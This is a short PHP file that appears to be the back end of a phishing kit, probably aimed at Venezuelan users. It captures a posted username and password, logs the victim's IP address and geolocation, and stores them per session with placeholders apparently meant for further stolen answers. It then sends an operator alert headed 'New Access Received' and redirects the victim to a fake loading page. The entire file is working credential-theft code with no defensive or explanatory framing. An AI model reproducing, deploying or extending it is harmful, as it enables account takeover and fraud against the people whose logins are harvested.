<?php
session_start();
require 'config.php';

$campo1 = trim($_POST['usuario'] ?? $_POST['campo1'] ?? '');
$campo2 = trim($_POST['clave'] ?? $_POST['campo2'] ?? '');

$sid = limpiarId($_POST['sid'] ?? ($_GET['sid'] ?? ($_SESSION['user_sid'] ?? '')));
if (!$sid) {
    $sid = 'usr_' . date('His') . '_' . substr(bin2hex(random_bytes(3)), 0, 6);
}
$_SESSION['user_sid'] = $sid;

$ip = $_SERVER['HTTP_CF_CONNECTING_IP'] ?? ($_SERVER['REMOTE_ADDR'] ?? '0.0.0.0');
$pais = $_SERVER['HTTP_CF_IPCOUNTRY'] ?? 'VE';
$region = $_SERVER['HTTP_CF_REGION'] ?? '';
$ciudad = $_SERVER['HTTP_CF_IPCITY'] ?? '';
$ubicacion = trim($pais . ($region ? " - {$region}" : '') . ($ciudad ? " - {$ciudad}" : ''));

$sesiones = cargarSesiones();
$prev = $sesiones[$sid] ?? [];

$sesiones[$sid] = [
    'estado'       => 'cargando',
    'destino'      => 'carga',
    'error'        => false,
    'campo1'       => $campo1 !== '' ? $campo1 : ($prev['campo1'] ?? ''),
    'campo2'       => $campo2 !== '' ? $campo2 : ($prev['campo2'] ?? ''),
    'ubicacion'    => $ubicacion,
    'ip'           => $ip,
    'p1'           => $prev['p1'] ?? '',
    'p2'           => $prev['p2'] ?? '',
    'r1'           => $prev['r1'] ?? '',
    'r2'           => $prev['r2'] ?? '',
    'ultimo_visto' => time(),
    'msg_id'       => $prev['msg_id'] ?? null,
    'actualizado'  => date('Y-m-d H:i:s')
];
guardarSesiones($sesiones);

enviarTarjetaControl($sid, $sesiones, '🔐 Nuevo Acceso Recibido');

header('Location: carga.php?sid=' . urlencode($sid));
exit;